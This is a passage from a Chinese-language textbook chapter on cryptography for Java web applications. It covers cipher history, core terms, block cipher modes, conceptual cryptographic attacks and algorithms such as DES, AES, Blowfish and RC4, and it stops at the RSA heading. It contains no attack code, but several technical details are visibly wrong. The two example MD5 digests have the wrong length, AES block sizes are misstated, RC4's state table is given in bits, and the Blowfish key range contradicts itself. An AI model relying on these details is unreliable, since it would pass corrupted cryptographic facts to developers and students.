数据保护是信息安全计划的主要目标。数据的机密性、完整性和可用性需要保持完好，组织才能顺利开展业务。我们将探讨可应用于 Java Web 应用程序的各种技术和实践，以保护应用程序存储、处理和传输的数据。本章将重点介绍维护 Java Web 应用程序处理的数据的机密性和完整性的方面。我们将深入探讨密码学的概念，并还将突出使用新版 Java EE 实现该技术的策略。

### 8.1 密码学概述

#### 8.1.1 密码学的发展

密码学（有时也称为密码编码学）可以定义为隐藏信息的实践和研究。这个词源自两个希腊单词，krypto（“隐藏，秘密”）和 graphto（“书写”）。密码学涉及通过一种方法将明文转换为不可读、无法解密的格式，这样只有消息的预期接收者才能使用相同的方法将消息从不可读格式转换回明文并读取它。

密码学的实践可以追溯到 4000 多年前。将军和军队在战争期间广泛使用它来交换秘密。密码学的著名使用者之一是尤利乌斯·凯撒，他开发了自己的加密系统，现在广为人知的是凯撒密码。凯撒密码系统依赖于消息中字母的替换。每个字母都被替换为再往后三位的字母。例如，单词 JAVA 会被加密为 MDYD。当另一位了解凯撒密码的人收到这条消息时，他将能够通过将消息中每个字母向后替换三个位置来解密该消息。在当今语境下，凯撒密码根本不被认为是强大的，但在古罗马时代，它一定确实非常有效，因为当时信息欺骗（尤其是秘密性质的）速度缓慢，有时甚至不存在。

凯撒密码的概念已应用于一种名为 ROT13 的现代密码学算法，其中字母被替换为再往后 13 位的另一个字母。ROT13 也被认为是一种极其薄弱的实现，主要用于 Usenet 论坛传播不当笑话，并将其伪装成神秘代码。

在两次世界大战期间，加密成为各国的重要需求。秘密发送消息和解密敌方消息的需求成为确立优势的重要考量因素。这促使密码学这门科学得以整体发展。第一次世界大战结束后不久，德国开发了一种加密系统，一台名为 Enigma 的机器。纳粹在第二次世界大战中广泛使用了这台机器。事实上，据说盟军密码分析员（破译者）能够解密大量消息，这被认为是盟军在第二次世界大战中早期取得胜利的主要原因之一。该系统被认为是安全的，因为可能的密钥数量非常庞大。Enigma 的机制基于若干构成 Enigma 机器的转子。Enigma 执行的密码学是一种简单的替换密码，其中一个字母被替换为另一个字母，但 Enigma 的复杂性在于其机制：每个转子会旋转预定的次数，以提供替换字母作为密钥的组成部分。例如，如果操作员在 Enigma 机器上按下按钮 A（明文消息中的一个字母），那么转子就会启动，在预定的转数后，可能会将 T 旋转为密文中的一个字母。Enigma 密码体制相当成功，但其缺陷之一是明文字母本身不能作为密文的一部分出现，这使得密码分析员能够排除被省略的字母，然后重新创建消息。

随着计算机的出现，密码学得到了极大的推动，因为复杂的数学算法是密码学的主要元素之一，而计算机能够处理复杂的数学运算。最著名的加密系统是 IBM 开发的一个名为 Lucifer 的项目。该项目后来被国家安全局采用，并于 1976 年命名为数据加密标准（DES）。DES 自诞生以来一直在使用，并且至今仍是密码学实现中极其流行的加密算法。

#### 8.1.2 密码学——术语和定义

在探讨密码学及其在 Java Web 应用程序中的实现之前，有必要探讨与密码学相关的某些关键术语，以便于理解本章其余部分。它们如下：

- 加密和解密
- 密码体制/加密算法/密码
- 密钥和密钥空间
- 替换和置换
- 对称算法和非对称算法
- 分组密码和流密码
- 初始化向量





- 加密模式
- 单向哈希函数
- MAC 和 HMAC

##### 8.1.2.1 加密与解密

加密是一个过程，通过该过程，可读数据（称为 _明文_（也称为明文））被转换为无法解读的数据，称为 _密文_。加密过程确保数据在被解密之前无法被读取和处理。明文通过加密系统，从而变得无法解读。解密是一个过程，通过该过程，同样的无法理解的密文通过加密系统，变得可读和可理解；即，明文。

加密过程涉及三个重要元素，即明文字符串/消息、加密算法和密钥。明文消息由加密算法处理，并结合一个密钥转换为密文。让我们借助一个示例来理解加密和解密的概念。例如，有一个保险柜，里面存放着珠宝，需要一个组合密码才能打开。想要从保险柜中取出珠宝的人需要知道打开保险柜的组合密码。一旦输入正确的组合密码，就可以打开保险柜并取出珠宝。珠宝类似于明文，它存放在保险柜内，并用组合密码锁定。保险柜是加密算法或用于加密明文的系统，而组合密码就是密钥。了解组合密码的用户可以输入组合密码并从保险柜中取出珠宝。

加密也称为 _编码_，解密也称为 _解码_。之所以这样做，是因为有些文化认为使用 _加密_ 一词具有冒犯性，因为它指的是将死者埋葬在墓中。加密和解密的过程在图 8.1 中有所突出。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_185_0.png)

**图 8.1** 加密和解密过程。

##### 8.1.2.2 密码系统

提供加密和解密的系统称为 *密码系统*。它可以使用硬件组件创建（请参阅上一节中的 Enigma 示例），也可以使用软件程序代码创建。密码系统使用加密算法及其密钥和必要组件。加密算法是一种复杂的数学函数，旨在将明文数据转换为密文数据，反之亦然。该算法可以简洁地概括为管理密码系统的规则和边界。加密算法还使用一串比特位，通常称为 *密钥* 来加密和解密。加密算法有时也被称为 *密码*。

##### 8.1.2.3 密钥和密钥空间

密码系统中的密钥应该是该密码系统中最机密的方面。当今大多数加密算法都是公开的，确保密文保密的唯一元素是密钥。密钥是一长串随机比特位，与加密算法结合使用，使数据变得不可理解。当消息的预期接收者需要读取数据时，使用的就是密钥。

密钥空间是可用于为加密算法创建密钥的值的范围。密钥空间的大小越大，密钥的复杂度越高，因此，入侵者破解密钥并使数据可读所需的努力也越大。例如，密钥“APPLE”远不如密钥“i@m@0ing2DmArKer4groCeries”复杂。攻击者会发现很难破解第二个密钥，因为加密算法提供了更大的密钥空间。当今的强加密算法通常提供 128 位及以上的密钥空间。密钥空间表示如下。例如，如果加密算法的密钥空间为 128 位，则密钥大小将为 2^128，这意味着攻击者可能需要尝试 2^128 种组合来找到密钥。

##### 8.1.2.4 替换与置换

替换是将消息中的一个字符替换为另一个字符的过程。凯撒密码提供了替换密码的理想示例，其中消息中的字母被替换为字母表中向后三位的另一个字母。当今一些最好的加密算法依赖于替换的概念，尽管它们比凯撒密码执行的基本替换复杂得多。

置换是指对值进行打乱的过程；密钥决定值被移动到的位置。当今最好的加密算法使用复杂的置换方式，这得益于在执行复杂置换时使用的复杂数学函数。当今最好的加密算法使用替换和置换的组合来执行加密过程，并确保生成的密文是随机的，攻击者无法通过检查值的频率来破解密码。

##### 8.1.2.5 初始化向量

通常，当使用特定的加密算法反复加密同一条消息时，每次都会生成相同的密文。在第二次世界大战期间，日本加密消息的重复性使美国密码分析人员能够推断并解密这些消息。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_187_0.png)

图 8.2 加密过程中的初始化向量。

初始化向量是引入加密过程的随机值，用于确保两条相同的明文消息在使用相同的加密算法和相同的密钥加密时，不会生成相同的密文。初始化向量被采用于分组和流密码中，这些密码在加密过程需要更多的随机性。在流密码中使用初始化向量时，会利用密钥流来执行加密和解密过程。密钥流是用于加密明文消息的随机或伪随机字符（密钥）的组合。初始化向量用于为密钥流增加更高程度的随机性。初始化向量用于为加密过程增加额外的复杂性层，当前针对初始化向量的软件实现基于从伪随机数生成器生成初始化向量，这些生成器根据密码学所需的一定程度的随机性生成数字。在加密过程中使用的初始化向量应随每个加密的数据记录而变化，并且相同的密钥下初始化向量也不应相同。但是，初始化向量可以以明文形式存储，因为它不必像密钥那样保密。初始化向量的概念在图 8.2 中有所说明。

##### 8.1.2.6 单向哈希函数

单向哈希函数可以简洁地定义为一种算法，它将处理的数据转换为一串比特位，称为哈希值或消息摘要。单向哈希函数是将任意长度的字符串转换为固定长度的随机值比特位字符串的函数。单向哈希函数由一个哈希算法组成，当与明文消息结合使用时，会转换为一串固定长度的不可理解的比特位，通常称为消息摘要或哈希值。顾名思义，单向哈希过程是一个不可逆过程，不同于加密，因为原始明文消息可以被解密。单向哈希函数在信息安全领域被广泛使用，包括数字签名，用于计算校验和以检测数据损坏，并将校验和作为消息身份验证码，等等。例如，文件的哈希值通常会发布在互联网上，供用户验证文件在下载过程中的完整性是否受到破坏。例如，用户下载了一个文件“mp3PlayerInstall.exe”，该文件的哈希值或校验和是从文件下载网站上发布的特定哈希值。用户可以在下载完成后比较下载文件的哈希值。如果哈希值相同，则用户知道文件的完整性保持完好；但是，如果哈希值不同，则用户意识到文件的完整性存疑，



要么是由于下载过程中数据损坏，要么是因为攻击者拦截网络流量并向下载的文件追加数据。例如，字符串“This book is Secure Java for Web Application Development”的哈希值使用MD5算法转换为固定长度的比特字符串“73bfb3f1da01976b3bd5775c253fa”。即使字符串以最疏忽的方式更改，字符串的哈希值也会受到影响。例如，如果之前的消息被更改为“this book is Secure Java for Web Application Development”，唯一的变化是单词“this”中的“T”变为小写，与之前的哈希值相比，哈希值将发生翻天覆地的变化，变为“fc2b782b889b5a8488826949ebcfb48c5”。哈希函数用于验证存储数据或传输中数据的完整性。

* MD5算法已在本章第8.2.2.5节中详细说明。

##### 8.1.2.7 MAC/HMAC

单向哈希函数是一种在没有密钥存在的情况下确保数据完整性的做法，而加密正是这种情况。但是，如果个人拦截带有哈希值的消息，修改消息，生成全新的哈希值，并将其转发给接收者，接收者无法确保消息是由发送者发送的，而非其他人。这就是消息认证码（Message Authentication Code）旨在解决的问题。消息认证码是一种在其操作中使用对称密钥的实现。消息认证码的工作方式如下。发送者将对称密钥与消息连接，并将其通过哈希算法，从而生成MAC。发送者将附加MAC值的消息发送给接收者。接收者只需获取消息并使用对称密钥进行连接。然后将其通过哈希算法，生成另一个MAC值。如果接收者生成的MAC值与发送者发送的MAC值相同，接收者可以确信消息是真实的。

#### 8.1.3 对称和非对称加密

对称加密是加密方法之一。对称加密是一种方法，其中明文与密钥一起通过加密算法生成密文，并且相同的密钥也用于加密算法来解密数据。例如，Bob想要发送一条消息，“Hi, I will be coming to your office on Friday”，并且他想使用特定密钥与对称加密算法对其进行加密。他加密后将其发送给Scott。Scott拥有Bob用于加密消息的相同密钥，并使用该密钥解密以阅读消息，并为Bob周五前往他的办公室做好准备。图8.3中的插图描绘了对称加密的过程。密钥是对称密钥加密方法中最重要的方面。用于加密数据的密钥和用于解密数据的密钥是同一个。因此，必须尽最大可能保持密钥的保密性。必须确保接收者拥有用于加密数据的相同密钥，这要求以安全的方式将密钥传递给接收者。

非对称加密也称为公钥加密。公钥加密包含两个密钥，即公钥和私钥，称为密钥对。公钥可以给任何人——甚至可以写在公园长椅上——但必须确保私钥仅由拥有该

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_189_0.png)

Figure 8.3 对称密钥加密—使用相同的密钥进行加密和解密。

密钥的个人或组织保留。使用密钥对中的一个密钥加密的数据只能由同一密钥对中的另一个密钥解密。私钥不得向任何人泄露。公钥加密是指使用一个密钥加密数据，并使用另一个密钥解密同一数据。例如，Bob想要将消息“I am coming to your office on Friday”发送给Scott。他将使用Scott的公钥加密消息并将其发送给Scott。这条消息只能由Scott使用其私钥解密。因此，Scott使用其私钥解密消息。这个例子表明，公钥加密可用于确保数据的机密性。Bob使用Scott的公钥加密消息。此过程确保消息只能使用Scott的私钥解密。非对称加密也可用于不可否认性。例如，如果Bob使用Bob的私钥而不是Scott的公钥加密了消息，那么Scott只能使用Bob的公钥解密同一消息。尽管此实现不确保机密性（因为Bob的公钥是公开的），但它确保不可否认性和身份验证，这意味着毫无疑问消息来自Bob。这是因为只有Bob才能访问他的私钥。图8.4说明了使用公钥-私钥对进行加密。

对称加密和非对称加密之间存在一些差异。它们如下：

- 对称加密比非对称加密快得多。已知对称加密比非对称加密快多达1000倍。这使得非对称加密不适用于加密大量数据。

- 与非对称加密不同，对称加密不提供身份验证和不可否认性。它仅用于加密数据的机密性。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_190_0.png)

Figure 8.4 非对称加密—使用公钥-私钥对进行加密。

- 对称加密需要一种安全的密钥分发方法。由于加密和解密只有一个密钥，在密钥交换过程中数据机密性丢失的可能性很高，因为密钥可能被攻击者拦截，攻击者可以使用它们来解密数据。这种问题与非对称加密无关。公钥可以分发给任何人，但个人的私钥需要保密。

- 对称加密存在可扩展性方面的缺点。与非对称加密相比，在系统中存在多个密钥时，试图保持其保密性可能会出现多种复杂情况。

- 非对称加密不仅更慢，而且需要具有更大的密钥大小，才能与密钥空间远小于对称算法的算法一样有效。

多种密码实现基于混合密码方法，该方法结合了对称和非对称加密系统。我们已经了解，非对称加密算法不适合加密大块数据，并且我们知道对称加密存在需要安全传输和可扩展性因素的缺点。混合加密系统解决了这些问题。混合加密系统以示例的形式说明：

- Bob获取Scott的公钥。
- Bob生成一个对称密钥，并使用对称加密密钥加密他的消息“Please don’t come to my office”。
- Bob然后使用Scott的公钥加密对称密钥。
- Bob将加密的对称密钥（使用Scott的公钥加密）和消息（使用对称密钥加密）都发送给Scott，Scott读取它。

#### 8.1.4 分组密码和流密码

对称密钥密码包含两种类型的密码——分组密码和流密码。分组密码是指将要加密的消息分割成固定长度的数据块。这些块将通过加密算法，其中执行多种数学函数用于替换和置换。例如，如果一个256位的明文数据块正在被128位的分组密码加密，那么分组密码将把数据块分割成两个128位的块并加密这些块。DES是IBM在20世纪70年代开发的最早的分组密码。分组密码在加密和解密数据时有多种操作模式，其中一些增加了加密过程的复杂程度，从而使攻击者难以破解加密数据。分组密码非常适合文件和数据库加密，因为数据可以分割成数据块进行加密和解密。

另一方面，流密码与分组密码截然不同。流密码将数据或消息视为流而不是块，流中的每个比特都要经过加密。流密码使用所谓的密钥流生成器，这只不过是基于用于加密和解密数据的给定密钥生成的流。流密码非常适合加密语音流量、流媒体等，其中数据无法分割成数据块进行加密。

#### 8.1.5 分组密码加密模式

对称分组密码具有加密模式，用于控制算法的工作方式。每种算法都有不同的模式，这些模式可能基于硬件/软件实现而开发。这些模式还因一种加密模式相对于另一种模式所提供的保护级别而异。加密模式及其特性如下：

- 电子密码本
- 密码块链
- 密码反馈
- 输出反馈

##### 8.1.5.1 电子密码本（ECB）

电子密码本加密模式非常容易理解。加密算法和密钥处理数据块以生成一个密文块。在ECB模式下，对于相同的数据块，使用相同的密钥，始终生成相同的密文块。虽然ECB是最快的模式，但也是最不安全的。原因很明显——ECB没有为加密过程提供任何随机性，从而导致如果使用相同的加密算法和相同的密钥加密相同的明文，就会出现模式问题。ECB是唯一不需要使用初始化向量的分组密码加密模式。如果明文块每次都提供相同的密文，数据块中的模式就没有很好地隐藏，密码分析员更容易破解明文。ECB的工作原理在图8.5中有所体现。

关于ECB有一个有趣的故事。流行的在线游戏 Phantasy Star Online: Blue Burst 使用Blowfish作为加密算法，ECB作为加密模式。作弊者经常使用“怪物被杀”加密的Blowfish数据块来快速获得游戏经验点，因为该消息每次都有相同的密文。






![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_192_0.png)

图 8.5 分组密码加密的电子密码本模式。

##### 8.1.5.2 密码块链模式

密码块链是一种分组密码加密模式，与电子密码本模式相比，它为加密过程提供了更高的随机性（和安全性）。CBC 采用一种系统，其中先前加密的数据块的密文与待加密的后续明文数据块一起使用。前一块的密文与后续块的明文组合充当初始化向量，为加密过程增加随机性。前一块的密文与后续块的明文进行异或运算，为加密过程增加更多复杂性和随机性。该过程对算法加密的所有数据块重复执行。为确保第一块数据以足够的随机性进行加密，实际初始化向量被引入该过程，从而避免为第一块待加密数据创建的空白不再成立。图 8.6 描绘了密码块链模式的工作原理。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_192_1.png)

图 8.6 密码块链—分组密码加密模式。

XOR 是数学中的异或运算符。当第一个位与第二个位的值不同时，XOR 返回 1。例如，在 XOR 中，0, 1 返回 1。但是，如果位值相同，则 XOR 返回 0。例如，1, 1 返回 0。XOR 在加密和解密中被广泛用于替换，明文与密钥进行异或运算以生成密文。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_193_0.png)

图 8.7 密码反馈模式—分组密码加密模式。

##### 8.1.5.3 密码反馈模式

密码反馈模式是一种非常有趣的分组密码加密模式。密码反馈模式允许分组密码充当流密码。涉及电子邮件和即时通信等数据传输的实现不能采用分组密码模式，因为这会导致数据被分块并通过网络发送，从而导致延迟和服务质量下降。密码反馈模式通过加密较小的数据块（例如，8 位）来解决加密大块数据的问题。与 CBC 相比，CFB 的工作方式类似。使用初始化向量和密钥生成密钥流。使用此密钥流对明文进行加密并将其转换为密文。第一块的密文与密钥一起用于生成第二个密钥流，该密钥流用于加密第二块，以此类推。CFB 模式可用于加密任意大小的块。图 8.7 说明了 CFB 模式。

##### 8.1.5.4 输出反馈模式

输出反馈模式或 OFB 与 CFB 非常相似。在 CFB 中，第一块使用从密钥和初始化向量生成的密钥流进行加密。对于后续密钥，密钥流是使用密钥以及前一块的密文生成的。在 OFB 中，第一块的加密方式与 CFB 类似，但后续块是使用前一密钥流与密钥的组合进行加密，形成另一个密钥流以用于加密后续块。必须指出，对于 CFB 和 OFB，CFB 的密文大小和 OFB 的密钥流大小需要与被加密的明文大小相同，从而提供最佳安全性。图 8.8 说明了分组密码加密的输出反馈模式。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_193_1.png)

图 8.8 输出反馈模式—分组密码加密模式。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_194_0.png)

图 8.9 计数器模式—分组密码加密模式。

##### 8.1.5.5 计数器模式

计数器加密模式作为一种分组密码加密模式也非常流行。计数器模式还允许将分组密码用作流密码并执行加密。从许多方面来看，计数器模式与 CFB 和 OFB 相似，但在计数器模式中，没有使用初始化向量来生成密钥流以向加密过程增加随机性。相反，计数器模式为每个加密的数据块使用一个递增计数器。由于后续数据块的加密不依赖于前一块的密文或密钥流（如 CFB 和 OFB 的情况），计数器模式速度非常快，块的加密可以并行执行，从而带来显著的性能优势。图 8.9 描绘了计数器模式。

#### 8.1.6 密码攻击

与安全领域的其他一切一样，多年来密码系统经历了大量攻击。加密算法在被认为适合行业采用之前，需要经过长时间的严格测试。密码分析被定义为在没有访问密钥或其他秘密信息的情况下获取明文消息的艺术与科学。这通常被称为破解。密码分析人员试图通过发现加密算法中的缺陷或密码系统的其他元素（如弱密钥等）来获取明文消息。密码学的目标是确保攻击者破解密码系统为数据提供的保护所需的工作量被提高到不可行的水平。例如，如果攻击者以每秒一个密钥的速度尝试破解 128 位 AES 密钥，则攻击者需要 149 万亿年才能破解，从而使其成为一项不可行的任务。如前所述，密码系统的强度来源于加密算法的强度以及与算法配合用于保护数据的密钥的强度。一些算法（如 DES）已被一种或多种攻击破解，但一些算法（如 Blowfish 和 AES）尚未被坚定的密码分析人员破解。以下是针对密码系统执行的攻击类型示例：

- 暴力攻击
- 已知明文
- 仅密文
- 选定明文和选定密文
- 中间相遇
- 侧信道攻击
- 线性密码分析和差分密码分析
- 生日攻击

##### 8.1.6.1 暴力攻击

暴力攻击是针对密码系统最常见的攻击类型。作为暴力攻击的一部分，攻击者会系统地尝试所有可能的密钥组合，以生成用于创建密文的明文。只要有足够的时间和有限的密钥长度，暴力攻击总是会成功。例如，DES 使用专用硬件在几天内就被破解了，而使用当前硬件和软件资源对使用强密钥的 AES 等算法进行暴力破解可能需要数年时间。暴力破解是用于加密数据最常用的攻击，因为它在执行时所需的技能水平最低。所有其他密码攻击都需要更高程度的知识和技能才能执行。

##### 8.1.6.2 已知明文

当攻击者拥有消息（或几条消息）的明文以及该消息（或这些消息）的相应密文，并利用这两个要素获取用于加密信息的密钥知识时，就会发生已知明文攻击。攻击者的意图是获取加密数据的一方所使用的密钥或一组密钥的知识。已知明文攻击曾被美国在二战中用于对抗德国；美国能够根据明文通信及其相应的密文获取密钥材料。例如，德国人每天在同一时间发送天气报告，而德语单词 Wetter（“weather”，英文）始终出现在消息的同一位置。基于此，美国情报部门能够使用逆向工程、推断和暴力破解来解密整条消息并获取密钥。

##### 8.1.6.3 仅密文

仅密文攻击是针对密码系统的常见攻击。仅密文攻击是指攻击者拥有消息（或多条消息）的密文，并试图获取



与那些密文消息对应的明文消息。例如，如果攻击者正在网络上嗅探流量，而用户通过加密的 HTTP 请求将用户名和密码详细信息发送到服务器，则攻击者可以访问包含用户名和密码的加密流量，但必须设法解密明文。对于像凯撒密码或 ROT13 这样的简单算法，攻击者可以使用频率分析来获取明文，但对于复杂的加密算法，攻击者可能不得不结合使用频率分析、暴力破解和推断来获取明文。仅密文攻击对 AES 或 Triple DES 等强大算法大多不成功。

##### 8.1.6.4 选定明文和选定密文攻击

选定明文攻击是指攻击者加密某些任意明文消息以分析生成的密文。攻击者在这种情况下的意图是更深入地了解密码系统。攻击者将利用这些知识来获取用于加密明文的密钥。选定明文攻击主要用于公钥加密实现，攻击者可以访问公钥（非常容易获得）来生成密文，然后分析密文以尝试获取相应的私钥，该私钥用于解密用公钥加密的数据。非随机化的公钥加密算法容易受到选定明文攻击，因为攻击者可以从任意明文生成多个密文消息并确定加密模式。例如，如果公钥加密算法对任意输入“Web 应用程序安全是当务之急”生成相同的密文，则攻击者可以在消息的加密密文中发现模式，并利用它来推导密钥。还普遍认为，任何能够防止选定明文攻击的密码算法，对仅密文攻击和已知明文攻击也是安全的。

选定密文攻击与选定明文攻击正好相反，攻击者选择要解密的密文，并在过程中获得明文（或其一部分）。这里的目标是获取加密和解密过程的密钥。

##### 8.1.6.5 中间相遇攻击

中间相遇攻击是一种毁灭性的攻击，可能发生在易受攻击的分组密码上。该攻击可用于针对使用多个密钥进行加密的加密算法，例如双重 DES。中间相遇攻击发生在使用两个密码进行加密和解密过程时。在这种情况下，使用两个密码和两个独立密钥进行加密，攻击者可能能够推导出中间密文的值（该值在应用所使用的两个密码的过程中生成）。让我们以针对双重 DES 的中间相遇攻击为例来说明这一点。DES 是一种具有 64 位密钥长度的分组密码（56 位实际密钥长度和 8 位奇偶校验位）。当 DES 被发现不足以提供保护时，开发了双重 DES，其中数据使用两个 DES 密钥加密两次。这导致了一种情况：攻击者使用第一个密钥加密明文，并获得加密过程产生的所有中间密文，然后解密密文以获得一个中间密文。当这些结果相遇时，密钥就为攻击者所知，数据可能面临风险。因此，尽管双重 DES 涉及两个密钥，每个密钥的密钥空间为 2^56 和 2^56，但其密钥强度仅相当于 2^56，而非 2^112。

##### 8.1.6.6 侧信道攻击

侧信道攻击并非真正直接影响密码系统的攻击。这些攻击旨在从加密算法的物理实现中获取有意义的信息，并根据对 CPU 周期（耗时）、使用的电压和发射的电磁辐射等因素的观察来解密明文或密钥，这些因素直接提供明文和其他有用信息。侧信道攻击已成功用于攻击带有 RSA 加密的 SSL，其中定时攻击被用于查找网络流量速度中的异常，并在几小时内获得了明文。

密码学家有时将侧信道攻击称为不公平，因为算法本身不会泄露密钥或明文，但重要的是要注意，攻击者的主要动机是获取数据或加密数据的密钥，他们通常不会采用公平的手段来做到这一点。

##### 8.1.6.7 线性和差分密码分析

线性密码分析围绕概率理论展开。攻击者对使用相同密钥加密的多个不同消息执行已知明文攻击。攻击者在获得这些消息后，分析这些值具有特定特征的概率，从中推导出用于加密明文消息的特定密钥。这里的目标是获取密钥或用于加密和解密目的的密钥的最高概率。

差分密码分析是一个过程，攻击者将两个明文消息通过加密过程并观察整个加密过程。由数据块的替换和转置创建的差异用于将概率值映射到可能的密钥值。概率最高的密钥很可能是用于加密过程的密钥。

##### 8.1.6.8 生日攻击

生日攻击依赖于这样一种理论：在任何有 23 人的房间里，有 50% 的机会其中两个人有共同的生日。单向哈希函数生成唯一的哈希值。当使用两个不同的输入运行单向哈希函数并在获得的结果中找到共同的哈希值时，就会发生生日攻击。这被称为碰撞攻击。当安全哈希函数不具备抗碰撞能力时，就会发生碰撞攻击。最著名的碰撞攻击之一是 2008 年针对 MD5 哈希算法的碰撞攻击，当时研究人员能够使用易受攻击的 MD5 算法生成伪造的数字证书并发起流氓证书颁发机构。

### 8.2 Web 应用程序的加密实现

#### 8.2.1 加密数据保护——入门

在当今通过 Web 应用程序在互联网上交易大量敏感信息的时代，将加密技术实施到 Web 应用程序中是关键的安全要求之一。重要的是要确保 Web 应用程序具有强大的访问控制和日志机制，并且是使用安全编码实践开发的。但是，这本身并不消除通过保护机制维护数据机密性和完整性的需求。让我们探讨一些数据保护背后的指导原则：

- 数据存储的必要性
- 各种数据保护技术

##### 8.2.1.1 数据存储的必要性

对静态数据保护而言，最重要的考虑点之一是该数据是否真的需要存储。这听起来可能很奇怪，考虑到组织会有意识地思考存储哪些数据、不存储哪些数据。然而，事实是，在许多情况下，组织并未审视存储信用卡信息、健康记录或个人身份信息等敏感数据的真实需求。经验法则是：存储的数据越多，就越需要保护。保护意味着需要花费时间和资源来确保受保护的数据始终受到保护。需要理解存储数据的真实业务需求；只有在真正有必要时才应存储数据。在某些情况下，可能存在用不需要那么安全的其他数据元素来替代敏感数据应用的可能性。例如，如果组织只需要使用与客户关联的唯一编号，它可以停止存储客户的社会安全号码，并改用生成的唯一编号。

##### 8.2.1.2 各种数据保护技术

重要的是要了解，不同的数据有不同的保护要求。加密虽然是保护数据的方法之一，但不是唯一方法。加密是考虑保护静态数据的个人首先想到的选项之一。处理得当时，加密是一个绝佳的选择。算法需要达到一定水平，密钥需要具有一定的复杂性，而且，还需要管理加密密钥，以确保密钥保留保护机密信息所需的复杂性和保密性。当需要以原始形式重新生成敏感信息时，需要将加密作为一种数据保护技术；在某些情况下，某些敏感信息不需要以原始形式重新生成；例如，用户密码可以轻松地进行单向哈希处理，其中用户密码的哈希值存储在数据库中，每次用户需要进行身份验证时，可以输入密码，将其转换为哈希值。从用户密码输入生成的哈希值可以与数据库中存储的哈希值进行比较，如果匹配，则可作为用户身份验证的基础。

截断是保护静态数据的另一种方式。当涉及信用卡信息时，截断技术被广泛使用。不需要存储信用卡信息但仍需要交易依据的实体可以将卡号截断为仅包含前六位或后四位数字，从而消除加密信息及处理随加密而来的相关密钥管理程序的需要。




#### 8.2.2 加密算法与哈希函数研究

加密算法是密码体制中最关键的方面之一。对受保护数据提供的强度取决于底层加密算法及其密钥和保密性的强度。当今最广泛接受的加密算法的源代码并非保密，通常对公众开放；这是因为普遍认为密钥是密码体制中唯一需要保密的元素。最广泛接受的加密算法经过了全世界密码分析人员的严格测试，只有在证明算法无法被破解后，才会被接受为行业标准。这些加密算法和单向哈希函数随着时间的推移而发展。我们将深入探讨一些流行的加密算法和单向哈希函数、它们的演变、实现及其特性：

- DES/3DES—数据加密标准
- AES—高级加密标准
- Blowfish
- RC4
- RSA
- PGP
- MD5
- SHA

##### 8.2.2.1 DES/Triple DES

数据加密标准（DES）由 IBM 于 1974 年为名为 Lucifer 的项目创建。DES 成为行业公认标准，是因为国家标准局（现称为美国国家标准与技术研究院，NIST）需要一种用于政府使用和保护其他机密信息的加密算法。随后，DES 于 1976 年被批准为联邦标准。DES 曾是商业实现中极受欢迎的标准，直到 1998 年被暴力攻击破解，这促使需要一种新的加密标准。

DES 是一种对称分组密码。它对 64 位的块进行操作，其中 64 位的明文块被转换为 64 位的密文块。DES 的密钥长度为 64 位，其中 56 位是真实密钥长度，8 位用于奇偶校验。¹ DES 是一种替换和置换密码，其中块要经过 16 轮替换和置换。

DES 后来被一种在其基础上开发的算法所取代，即三重 DES 或 3DES。三重 DES 的开发旨在为 DES 增加更大密钥长度的元素，而无需开发全新的加密算法。三重 DES 使用三个 DES 密钥来加密和解密数据，块要经过 48 轮替换和置换，从而增加了加密数据的抗性。然而，与使用 DES 加密数据的过程相比，三重 DES 的加密和解密过程需要三倍的时间。除了这些差异之外，DES 和三重 DES 之间的主要区别在于密钥。使用三重 DES 加密数据有三种可用的密钥选项，每种密钥选项为密码体制保护的数据提供不同级别的安全性。

- 密钥选项 1：密码体制的三个密钥均不同，即 Key 1 ≠ Key 2 ≠ Key 3。这是最安全的密钥选项，因为它提供 168 位（56 位 × 3 个密钥）的密钥长度。
- 密钥选项 2：在此密钥选项中，三个密钥中有两个相同。Key 1 = Key 3，而 Key 2 不同。与密钥选项 1 相比，这提供了较低级别的安全性。
- 密钥选项 3：在此选项中，三个密钥均相同，这使得三重 DES 并不比 DES 更安全。

我们在本章第 8.1.5 节中之前讨论过对称加密算法的分组密码加密模式。重要的是要记住，DES 和三重 DES 都可以使用这些加密模式中的任何一种来实现。本章后面将详细讨论的 Java 加密扩展支持 DES 和三重 DES。

##### 8.2.2.2 AES

高级加密标准（AES）是美国政府采用的一种加密标准。AES 是一种对称分组密码，密钥长度和分组长度分别为 128 位、192 位和 256 位，其中 128 位密钥对应 10 轮，192 位密钥对应 12 轮，256 位密钥对应 14 轮。AES 现已取代三重 DES，成为美国政府采用的标准算法。该算法之前称为 Rijndael（发音为 Rain-dahl），从竞赛中的多个候选算法中选出，并更名为高级加密标准。自被接受为标准以来，AES 在基于硬件和软件平台的多种密码学实现中变得极其流行。

##### 8.2.2.3 Blowfish

Blowfish 是一种由 Bruce Schneier 于 1993 年开发的基于密钥的对称算法。Blowfish 是一种对称分组密码，对 64 位的块进行操作。然而，其密钥长度可在 32 位到 448 位之间变化。Blowfish 是一种未获专利的算法，自诞生起便对公众开放。它被设计为 DES 的替代品，但被 AES 所掩盖，尽管它至今尚未被破解。Blowfish 由于其约 4 KB 的低内存占用，在软件实现中非常流行。Blowfish 是 Java 加密扩展支持的算法之一。Java 中的 Blowfish 实现可以生成不同长度的密钥，范围从最小 40 位到最大 448 位，其中 128 位为最小值。

##### 8.2.2.4 RC4

RSA 算法的开发者之一 Ronald Rivest 开发了 RC4，也称为 ARCFOUR。RC4 是一种非常流行的流密码，以其在加密和解密过程中的速度而闻名。RC4 的密钥长度可以在 1 到 256 位之间，用于初始化一个 256 位的状态表。状态表用于生成伪随机字节，进而用于生成伪随机流，该流与明文进行 XOR 运算以生成密文。RC4 已被用于包括 Oracle 和 Lotus Notes 在内的多种商业实现。事实上，无线等效隐私（WEP）也使用 RC4 来保护无线网络。RC4 最初是一种商业秘密，但其源代码被一名匿名人士发布在一个网络论坛上。2001 年，该算法遭到攻击并被破解，结果发现 RC4 以一种不安全且非随机的方式泄露关于密钥的信息。这被用来破解该算法，并进一步用于破解 WEP。RC4 的其他一些实现包括 Windows 机器的远程桌面协议以及 PDF 密码。

##### 8.2.2.5 RSA

